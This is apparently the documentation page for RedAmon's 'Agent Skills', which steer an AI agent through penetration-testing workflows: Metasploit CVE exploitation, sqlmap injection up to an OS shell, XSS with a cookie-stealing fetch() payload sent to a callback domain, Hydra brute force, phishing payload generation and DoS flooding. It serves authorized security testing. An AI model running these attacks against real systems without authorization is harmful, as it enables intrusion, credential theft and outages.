# Agent Skills

RedAmon uses **agent skills** to guide the AI agent through specific exploitation workflows. Each skill defines the tools, workflow steps, and phase-specific behavior the agent follows when executing an attack. Skills are divided into two categories: **built-in skills** (shipped with RedAmon) and **user skills** (custom `.md` files you upload).

---

## Table of Contents

1. [Overview](#overview)
2. [User Agent Skills](#user-agent-skills)
   - [Uploading a New Skill](#uploading-a-new-skill)
   - [Writing a Skill File](#writing-a-skill-file)
   - [Enabling Skills per Project](#enabling-skills-per-project)
3. [How Classification Works](#how-classification-works)
   - [Classification Badge](#classification-badge)
4. [Built-in Skills](#built-in-skills)
   - [CVE (MSF)](#cve-msf)
   - [SQL Injection](#sql-injection)
   - [Cross-Site Scripting (XSS)](#cross-site-scripting-xss)
   - [Hydra Credential Testing](#hydra-credential-testing)
   - [Social Engineering Simulation](#social-engineering-simulation)
   - [Availability Testing](#availability-testing)
5. [Unclassified Fallback](#unclassified-fallback)

---

## Agent Skills vs Chat Skills

RedAmon also has a separate **Chat Skills** system for on-demand reference injection via `/skill` in the chat. If you are looking for that, see [Chat Skills](Chat-Skills).

**Quick distinction:**
- **Agent Skills** (this page) = phase-aware attack workflows that drive classification and tool routing. The agent follows them step by step.
- **Chat Skills** = tactical reference docs (tool playbooks, vulnerability guides) injected on the fly when you need them. They do not affect classification.

For a full comparison table, see [Chat Skills > Complete Skill System Comparison](Chat-Skills#complete-skill-system-comparison).

---

## Overview

The agent supports two types of agent skills:

| Type | Skills | Description |
|------|--------|-------------|
| **Built-in** | CVE (MSF), SQL Injection, Cross-Site Scripting, Credential Testing, Social Engineering Simulation, Availability Testing | Ship with RedAmon. The agent has built-in knowledge of these workflows — no `.md` file is needed. |
| **User** | Any custom skill you upload | Custom `.md` files that define reconnaissance, exploitation, and post-exploitation steps for any technique (SSRF, file upload, privilege escalation, etc.). |

| # | Skill | Badge | Classification Key | Type |
|---|-------|-------|--------------------|------|
| 1 | **CVE (MSF)** | CVE/MSF (orange) | `cve_exploit` | Built-in |
| 2 | **SQL Injection** | SQLi (cyan) | `sql_injection` | Built-in |
| 3 | **Cross-Site Scripting** | XSS (green) | `xss` | Built-in |
| 4 | **Hydra Credential Testing** | BRUTE (purple) | `brute_force_credential_guess` | Built-in |
| 5 | **Social Engineering Simulation** | PHISH (pink) | `phishing_social_engineering` | Built-in |
| 6 | **Availability Testing** | DoS (red) | `denial_of_service` | Built-in |
| 7 | **User Skills** | SKILL (blue) | `user_skill:<id>` | User |
| 8 | **Unclassified Fallback** | grey | `<term>-unclassified` | Automatic |

Each skill provides **workflow prompts** that guide the agent step by step. The unclassified fallback is used when no skill matches — the agent uses all available tools generically.

---

## User Agent Skills

User agent skills let you teach the agent **custom attack workflows** that go beyond the built-in CVE/credential-testing/social-engineering paths. Each skill is a Markdown (`.md`) file that describes the complete attack workflow — from reconnaissance through exploitation to post-exploitation.

**Key difference from built-in skills**: The agent has no prior knowledge of your custom skill. The `.md` content is injected directly into the agent's prompt in **all three phases** (informational, exploitation, post-exploitation), so the agent sees your instructions throughout the entire session.

Each user skill has an optional **description** field — a short summary (1-2 sentences) that tells the Intent Router what the skill is about. This is used for classification instead of truncating the skill content, saving tokens and improving accuracy. You can add or edit descriptions from Global Settings.

### Uploading a New Skill

User agent skills are uploaded from the **Global Settings** page (`/settings`), under the **Agent Skills** section.

<!-- Screenshot: global-settings-attack-skills.png — The Global Settings page showing the Agent Skills section with the Upload button, file input, and skill name modal -->
![Global Settings — Agent Skills Upload](images/global-settings-attack-skills.png)

**Steps:**

1. Navigate to **Global Settings** (gear icon in the top bar, far right)
2. Scroll to the **Agent Skills** section
3. Click **Upload Skill (.md)** and select your Markdown file
4. A modal appears — enter a **descriptive name** and an optional **description** (1-2 sentences summarizing what this skill does, used by the LLM to classify requests — e.g., "SQL injection testing against web app parameters using sqlmap")
5. Click **Upload** — the skill is saved and immediately available for all projects

You can delete skills from the same section. Deleting a skill automatically removes it from all project configurations.

### Editing a Skill Description

Each skill in the Global Settings list has a **pencil icon** (edit) button. Click it to update the skill's description — this is the short summary the Intent Router uses to decide when to select this skill. Without a description, the first 500 characters of the markdown content are used as a fallback.

### Writing a Skill File

A skill `.md` file should contain:

1. **When to Classify Here** — Keywords and scenarios that trigger this skill (helps the LLM classify correctly)
2. **Phase 1: Reconnaissance (Informational)** — What to discover before exploitation (injection surfaces, technology stack, parameters)
3. **Phase 2: Exploitation** — Step-by-step attack workflow with tool commands
4. **Phase 3: Post-Exploitation** _(optional)_ — What to do after a successful exploit (data extraction, privilege escalation)
5. **Reporting Guidelines** — What to include in findings
6. **Important Notes** — Guardrails, flags, limits

**Example — SQL Injection skill:**

```markdown
# SQL Injection Attack Skill

## When to Classify Here
Use this skill when the user requests testing for SQL injection vulnerabilities, including:
- Testing web application forms, URL parameters, or API endpoints for SQLi
- Exploiting known SQL injection points
- Extracting data from databases via injection

## Workflow

### Phase 1: Reconnaissance (Informational)
1. **Identify injection surfaces** — Use `query_graph` to find web applications,
   HTTP services, and known endpoints on the target.
2. **Discover parameters** — Use `kali_shell` to run directory/parameter discovery:
   ```
   katana -u http://<target> -d 2 -jc -o urls.txt
   ```
3. **Check technology stack** — Identify the backend database from service banners
   or known stack info in the graph.

Once surfaces are identified, **request transition to exploitation phase**.

### Phase 2: Exploitation
1. **Automated scan with sqlmap**:
   ```
   sqlmap -u "http://<target>/page?id=1" --batch --level=3 --risk=2 --random-agent
   ```
2. **Manual verification** — For confirmed injection points:
   ```
   sqlmap -u "<url>" -p <param> --dbs --batch
   sqlmap -u "<url>" -p <param> -D <database> --tables --batch
   ```

## Reporting Guidelines
- Endpoint and parameter, injection type, database type, impact demonstration

## Important Notes
- Always use `--batch` with sqlmap to avoid interactive prompts
- Do NOT dump entire databases — extract only enough to prove the vulnerability
```

The agent reads this file verbatim in its system prompt and follows the steps for each phase.

### Example Skill Files

Download these ready-to-upload skill files as starting templates:

- **[SQL Injection Skill](docs/sql-injection-skill.md)** — sqlmap-based workflow covering parameter discovery, automated scanning, database enumeration, and post-exploitation (OS shell, file read)
- **[Cross-Site Scripting (XSS) Skill](docs/xss-skill.md)** — reflected, stored, and DOM-based XSS testing with WAF bypass techniques and impact demonstration

Upload them directly in **Global Settings > Agent Skills** or use them as templates to write your own.

### Community Skills

A growing collection of ready-to-use attack skill files contributed by the community. Each one is a battle-tested `.md` workflow you can upload directly via **Global Settings > Agent Skills** and start using immediately.

> Looking for community **Chat Skills** (reference docs, tool guides)? See [Chat Skills > Community Chat Skills](Chat-Skills#community-chat-skills).

| Skill | Author | Focus | Highlights |
|-------|--------|-------|------------|
| **[API Security Testing](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/api_testing.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | JWT exploitation, GraphQL attacks, REST API vulns, 403 bypass | 20+ HackerOne report refs, jwt_tool/graphql-cop/ffuf workflows |
| **[XSS Exploitation](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/xss_exploitation.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | Reflected, stored, DOM-based XSS, WAF bypass | HackerOne refs, mutation XSS, framework-specific escapes |
| **[SQL Injection Exploitation](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/sqli_exploitation.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | Advanced SQLi beyond sqlmap basics | HackerOne refs, JSON/HPP/chunked bypass, Django/Rails CVEs |
| **[SSRF Exploitation](https://github.com/samugit83/redamon/blob/master/agentic/community-skills/ssrf_exploitation.md)** | [@Shafranpackeer](https://github.com/Shafranpackeer) | Server-side request forgery, cloud metadata, DNS rebinding | HackerOne refs, IMDSv2 bypass, URL parser confusion |

**How to use:** Click any skill above, download the `.md` file, then go to **Global Settings** (`/settings`) and upload it in the **Agent Skills** section. Skills are stored per user -- each user uploads and manages their own set of skills. Once uploaded, the skill becomes available as a toggle in all project settings, and the agent will follow its workflow step by step during pentest sessions.

#### Share Your Skills with the Community

Built a custom attack skill that works well? Share it! The community grows stronger when pentesters contribute their field-tested workflows.

**How to contribute:**

1. Create your `.md` skill file following the [Writing a Skill File](#writing-a-skill-file) format above
2. Test it in your RedAmon instance by uploading it via Global Settings
3. Once you are happy with the results, fork the repo and add your `.md` file to the [`agentic/community-skills/`](https://github.com/samugit83/redamon/tree/master/agentic/community-skills) folder
4. Open a Pull Request with a short description of what the skill covers and what tools it uses

Every contribution helps the community tackle new attack surfaces faster. Whether it is a niche technique like WebSocket hijacking or a comprehensive methodology like cloud pentesting, your workflow can save other pentesters hours of prompt engineering.

### Enabling Skills per Project

Each project can independently enable or disable any combination of built-in and user skills. This is configured in the project's **Agent Skills** tab (Tab 13 in the project form).

<!-- Screenshot: project-settings-attack-skills.png — The Agent Skills tab in project settings showing built-in skill toggles (CVE, Credential Testing, Social Engineering Simulation) and user skill toggles -->
![Project Settings — Agent Skills Tab](images/project-settings-attack-skills.png)

**Behavior:**
- **All skills are enabled by default** — newly uploaded user skills are automatically available in all projects
- **Toggle OFF** to exclude a skill from classification for that project
- **If no user skills exist**, a link to Global Settings is shown so you can upload one
- Disabled skills are excluded from the classification candidates — the agent will never select them

---

## How Classification Works

When you send a message to the agent, the **Intent Router** (an LLM classification step) runs once at the start of each new objective. It analyzes your request and determines:

1. **Phase**: Is this informational (reconnaissance) or exploitation (active attack)?
2. **Agent skill**: Which skill matches the request?

The classification considers **all enabled skills** for the current project — both built-in and user. To minimize token usage, the classification prompt uses **lightweight summaries** rather than full workflow details: built-in skills use short keyword-based descriptions, and user skills use the `description` field (or the first 500 characters of content as fallback):

```
User request
    │
    ├── Mentions SQL injection, SQLi, sqlmap, database dump, union/blind injection?
    │   └── sql_injection
    │
    ├── Mentions XSS, cross-site scripting, DOM sinks, dalfox, blind XSS, CSP bypass?
    │   └── xss
    │
    ├── Mentions CVE ID, vulnerability, or exploit module?
    │   └── cve_exploit
    │
    ├── Mentions password, brute force, credentials, wordlist?
    │   └── brute_force_credential_guess
    │
    ├── Mentions phishing, payload, malicious document, msfvenom?
    │   └── phishing_social_engineering
    │
    ├── Mentions DoS, denial of service, flooding, crash?
    │   └── denial_of_service
    │
    ├── Matches a user skill's description (or content preview)?
    │   └── user_skill:<id>  (e.g., XXE, JWT abuse)
    │
    ├── Matches a known technique but no skill?
    │   └── <term>-unclassified  (e.g., ssrf-unclassified)
    │
    └── General recon with no specific attack intent?
        └── recon-unclassified
```

The classification determines which workflow prompts the agent sees — regardless of phase. **All built-in skills inject their full workflow** into the agent's prompt from the start of the session, so the agent has structured guidance throughout both informational and exploitation phases. **User skills inject their full `.md` content** in the same way.

### Classification Badge

Once classified, the **agent skill badge** appears in the agent drawer's status bar next to the phase indicator. It shows throughout all phases (informational, exploitation, post-exploitation).

**Hover the badge** to see a tooltip with all available skills organized by group (Built-in / User Skills), with:
- A **checkmark** on the currently classified skill
- **OFF** label on disabled skills (greyed out)

---

## Built-in Skills

Built-in skills ship with RedAmon. Each has a dedicated workflow prompt that is injected into the agent's system prompt from the start of the session, guiding the agent step by step through the attack methodology.

### CVE (MSF)

**Classification**: `cve_exploit`
**Badge**: CVE/MSF (orange)
**Tools**: `metasploit_console`, `kali_shell`, `execute_code`

The agent searches for a matching Metasploit exploit module, configures target parameters and payload (reverse/bind shell), and fires the exploit. Supports both statefull (Meterpreter session) and stateless (one-shot command) post-exploitation.

**12-Step Workflow:**

1. `search CVE-XXXX-XXXXX` — find exploit module
2. `use exploit/path/...` — load module
3. `info` — get module description
4. `show targets` — list OS/app versions
5. `show options` — display configurable params
6. `set TARGET <N>` — select target type
7. `show payloads` — list compatible payloads
8. `set CVE CVE-XXXX-XXXXX` — set CVE variant
9. `set PAYLOAD <payload>` — choose payload
10. `set RHOSTS/RPORT/SSL` — configure connection
11. `set LHOST/LPORT` (or CMD) — mode-specific options
12. `exploit` — execute

**No-Module Fallback**: When no Metasploit module exists for a CVE, the agent falls back to manual exploitation using `execute_code`, `kali_shell`, `execute_nuclei`, and `execute_curl` with PoC scripts.

---

### SQL Injection

**Classification**: `sql_injection`
**Badge**: SQLi (cyan)
**Tools**: `kali_shell` (sqlmap, interactsh-client), `execute_curl`, `execute_code`

SQL injection testing using SQLMap and manual techniques. Covers error-based, union-based, blind boolean, blind time-based, and out-of-band (OOB) DNS exfiltration via interactsh-client.

**7-Step Workflow:**

1. **Target Analysis** — `execute_curl` baseline request to identify injectable parameters, technology stack, and DBMS hints
2. **SQLMap Detection** — `kali_shell` runs sqlmap with configured level/risk to detect injection points and DBMS
3. **WAF Bypass** — if WAF detected, retry with tamper scripts (space2comment, randomcase, charencode, etc.)
4. **Exploitation** — based on detected technique: error-based/union (fast), blind boolean/time-based, or OOB DNS exfiltration
5. **Long Scan Mode** — for scans exceeding 120s: background sqlmap process with polling
6. **Data Extraction** — prioritized: banner → current user → databases → tables → columns → dump
7. **Post-SQLi Escalation** — file read (`--file-read`), file write (`--file-write`), OS shell (`--os-shell`)

**OOB DNS Exfiltration**: For blind injection where time-based is too slow, the agent starts `interactsh-client` as a background process to get a registered callback domain, injects OOB payloads (DBMS-specific), and polls for DNS interactions containing exfiltrated data.

**Payload Reference**: The workflow includes static reference tables for auth bypass payloads, WAF bypass encodings, tamper scripts, and DBMS-specific error/time-based payloads.

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| SQLMap Level | 1 | Injection test depth (1-5). Higher = more payloads, headers, cookies tested |
| SQLMap Risk | 1 | Payload aggressiveness (1-3). Higher = OR-based and heavy payloads |
| Tamper Scripts | _(empty)_ | Comma-separated SQLMap tamper scripts for WAF bypass (e.g., `space2comment,randomcase`) |

#### Example Workflow

> **You**: "Try SQL injection on http://target.com/login.jsp"

1. **Step 1**: Agent sends baseline request with `execute_curl`, identifies POST form with `uid`/`passw` parameters, server is Apache-Coyote (Tomcat)
2. **Phase transition**: Agent requests transition to exploitation
3. **Step 2**: Agent runs `sqlmap -u ... --data='uid=test&passw=test' -p uid --batch --random-agent --dbs`
4. **Step 4**: If sqlmap detects injection → enumerates databases, extracts tables and data
5. **Step 7**: If privileges allow → attempts file read, OS shell

---

### Cross-Site Scripting (XSS)

**Classification**: `xss`
**Badge**: XSS (green)
**Tools**: `execute_curl`, `execute_playwright`, `kali_shell` (dalfox, kxss, interactsh-client), `execute_code`, `query_graph`

End-to-end XSS testing covering reflected, stored, DOM-based, and blind XSS. The agent runs a structured discovery sweep, detects the injection context surrounding each reflected canary, picks payloads matched to that context, and proves execution with the Playwright dialog handler. Falls back to dalfox automated WAF evasion when manual payloads are filtered, and to interactsh-client OOB callbacks for stored payloads that fire only in privileged contexts (admin viewers).

**8-Step Workflow:**

1. **Reuse recon** — `query_graph` pulls existing Endpoints, Parameters, Forms, BaseURLs, and Technologies from the graph before re-discovering anything. After Step 1 the agent transitions to exploitation.
2. **Surface input vectors** — `execute_playwright` renders the target with a real browser to enumerate `<form>`, `<input>`, URL params, and inline JS sources (`location.hash`, `document.referrer`, `postMessage`, `localStorage`) that curl alone misses.
3. **Canary reflection sweep** — `execute_curl` injects the canary `rEdAm0n1337XsS` into every parameter (query, body, header, cookie) and inspects 30 chars of context around each reflection to classify it: HTML body, attribute (quoted/unquoted), JS string, JS code, CSS, URL, or DOM fragment.
4. **Per-char filter probe** — `kali_shell` runs kxss against every reflecting parameter to learn which dangerous chars (`< > " ' ( ) ;`) survive unescaped. This eliminates blind tag-spraying — if `<` is encoded but `"` is not, only attribute-breakout payloads are tried.
5. **Context-aware payload selection** — payloads are picked from the reference table matched to BOTH the detected context AND the surviving chars.
6. **DOM XSS via Playwright script mode** — installs init scripts that monkey-patch `innerHTML`, `eval`, and `document.write` to log every value passed in, then navigates with source-tainted URLs (hash/search/referrer/postMessage/localStorage).
7. **Verify execution** — Playwright `page.on("dialog", ...)` captures `alert()`/`confirm()`/`prompt()` firings — the canonical proof. Captured dialog message + URL are recorded as the PoC artifact.
8. **WAF / filter bypass via dalfox** — only triggered if Steps 4–6 fail. Runs in background mode (`dalfox url URL --silence --waf-evasion --deep-domxss --mining-dom`), polled like the SQLi long-scan pattern.

**OOB / Blind XSS Workflow** (gated on the `XSS_BLIND_CALLBACK_ENABLED` setting): identical setup pattern to the SQLi OOB workflow — `interactsh-client` runs as a background process to register a callback domain, payloads embedding `fetch('http://REGISTERED_DOMAIN/?c='+document.cookie)` are submitted into stored fields (comments, profile bios, support tickets), and the agent polls the interactsh log for `protocol: http` entries containing exfiltrated cookies.

**Payload Reference**: the workflow includes static reference tables for HTML body / attribute / JS string / JS code / URL / CSS / DOM-fragment payloads, plus polyglots (Brute Logic), a 12-row WAF bypass encoding table, and a 9-row CSP bypass shortcut table covering `unsafe-inline`, `unsafe-eval`, JSONP gadgets, nonce reuse, AngularJS template injection, and `<base>` tag hijack.

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| dalfox WAF evasion | true | Allow dalfox automated WAF/filter bypass when manual payloads fail |
| Blind callback enabled | false | Allow interactsh-based blind XSS callbacks (sends data OOB to oast.fun — opt-in) |
| CSP bypass guidance | true | Include the CSP bypass reference table in the workflow prompt |

#### Example Workflow

> **You**: "Test for XSS on the search field at http://target.tld/?q=test"

1. **Step 1**: Agent runs `query_graph` for endpoints/parameters on `target.tld`, finds `/search?q=` already mapped from recon
2. **Phase transition**: Agent requests transition to exploitation
3. **Step 3**: Agent injects canary into every discovered parameter; canary reflects unescaped inside `<h2>Results for "..."</h2>` → HTML body context
4. **Step 3b**: kxss reports `[" ' < > $ | ( ) ` : ; { }]` survive unfiltered → tag injection works
5. **Step 4**: Picks `<svg onload=alert("PROOF")>` from the HTML body payload list
6. **Step 6**: Playwright dialog handler captures `dialog (alert): PROOF` → XSS confirmed
7. **Completion**: Reports the URL + payload + captured dialog as the proof artifact

---

### Hydra Credential Testing

**Classification**: `brute_force_credential_guess`
**Badge**: BRUTE (purple)
**Tool**: `execute_hydra`

Uses THC Hydra to test credentials against 50+ authentication protocols. The agent automatically selects appropriate wordlists, configures protocol-specific parameters, and establishes access after credentials are discovered.

**Supported protocols include**: SSH, FTP, RDP, VNC, SMB, Telnet, MySQL, MSSQL, PostgreSQL, Oracle, MongoDB, Redis, POP3, IMAP, SMTP, HTTP Basic, HTTP POST form, Tomcat, WordPress, Jenkins, and many more.

**Configuration**: Threads, timeouts, extra checks, and retry strategies are configurable per project in the **Agent Skills** tab. See [Project Settings Reference > Hydra Credential Testing](Project-Settings-Reference#hydra-credential-testing).

---

### Social Engineering Simulation

**Classification**: `phishing_social_engineering`
**Badge**: SE (pink)
**Tools**: `kali_shell` (msfvenom), `metasploit_console` (handler, web_delivery), `execute_code` (email sending)

This skill covers authorized social engineering simulation as part of a penetration testing engagement. It guides the agent through payload generation, delivery mechanism setup, and handler configuration for testing an organization's human-layer defenses.

**Requires**: Explicit written authorization for social engineering testing in the Rules of Engagement (RoE). The skill is automatically disabled when the RoE does not permit social engineering.

**Workflow**: The agent follows a structured workflow — determine target platform and delivery method, set up the Metasploit handler, generate the payload or delivery mechanism, verify generation, and report the artifacts for the tester to deliver through the agreed-upon channel.

**Configuration**: Social engineering simulation settings (SMTP configuration for authorized email delivery) are configurable per project in the **Agent Skills** tab.


### Availability Testing

**Classification**: `denial_of_service`
**Badge**: DoS (red)
**Tools**: `metasploit_console`, `kali_shell` (hping3, slowhttptest), `execute_code`, `execute_curl`

Disrupts service availability using flooding, resource exhaustion, and crash exploits. Unlike other skills, DoS does **not** provide access — the agent uses `action="complete"` after verifying impact and **never** transitions to post-exploitation.

#### Key Differences from Other Skills

- **No post-exploitation** — DoS disrupts, it doesn't grant access
- **Vector-based tool selection** — each DoS category has its own optimal tool (not a global priority)
- **Assessment-only mode** — optional safety setting to only check for vulnerabilities without attacking
- **Forbidden in stealth mode** — all DoS techniques are inherently noisy

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| Max Duration | 60s | Max seconds per individual DoS attempt |
| Max Attempts | 3 | Max different vectors to try before reporting resilient |
| Concurrent Connections | 1000 | Connections for app-layer DoS (slowloris, slowhttptest) |
| Assessment Only | Off | Only check for DoS vulnerabilities without attacking |

#### DoS Vector Categories

| Category | Tool | When to Use |
|----------|------|-------------|
| Known CVE DoS | `metasploit_console` | Confirmed DoS CVE (MS12-020, MS15-034, etc.) |
| HTTP Application DoS | `kali_shell` → slowhttptest | HTTP/HTTPS web servers (slowloris, slow POST, range) |
| Layer 4 Flooding | `kali_shell` → hping3 | Generic TCP/UDP/ICMP flood |
| Application Logic DoS | `execute_code` | ReDoS, XML bomb, GraphQL depth, zip bomb |
| Single-Request Crash | `execute_curl` | Malformed header or overflow triggers crash |

#### Example Workflow

> **You**: "DoS the web server on 10.0.0.5"

1. **Informational phase**: Agent queries graph for service info, runs `nmap -sV`, researches known DoS CVEs
2. **Classification**: Classified as `denial_of_service`
3. **Exploitation phase**: Agent selects vector (e.g., slowloris for Apache), executes `slowhttptest`, verifies impact with `curl`
4. **Completion**: Reports success/failure with `action="complete"` — no post-exploitation

---

## Unclassified Fallback

**Classification**: `<descriptive_term>-unclassified` (e.g., `ssrf-unclassified`, `file_upload-unclassified`)
**Badge**: grey
**Tools**: All available exploitation tools

When no skill (built-in or user) matches the request, the classifier generates a descriptive snake_case term followed by `-unclassified`:
- "Test for SSRF on the API" → `ssrf-unclassified`
- "Upload a web shell" → `file_upload-unclassified`
- "Try directory traversal" → `directory_traversal-unclassified`
- "Show me the attack surface" → `recon-unclassified`

The agent uses all available tools generically without a mandatory workflow. The ReAct reasoning loop handles these based on the LLM's general knowledge.

> **Tip**: Instead of relying on the unclassified fallback, consider **uploading a user skill** for your technique. A custom `.md` file with specific tool commands and workflow steps will produce significantly better results than the generic fallback.

---

## Next Steps

- **[AI Agent Guide](AI-Agent-Guide)** — full guide to the AI agent chat interface, phases, and tools
- **[Project Settings Reference](Project-Settings-Reference)** — configure Hydra, phishing SMTP, and tool phase restrictions
- **[EvoGraph — Attack Chain Evolution](EvoGraph-Attack-Chain-Evolution)** — how attack chains and findings are tracked across sessions
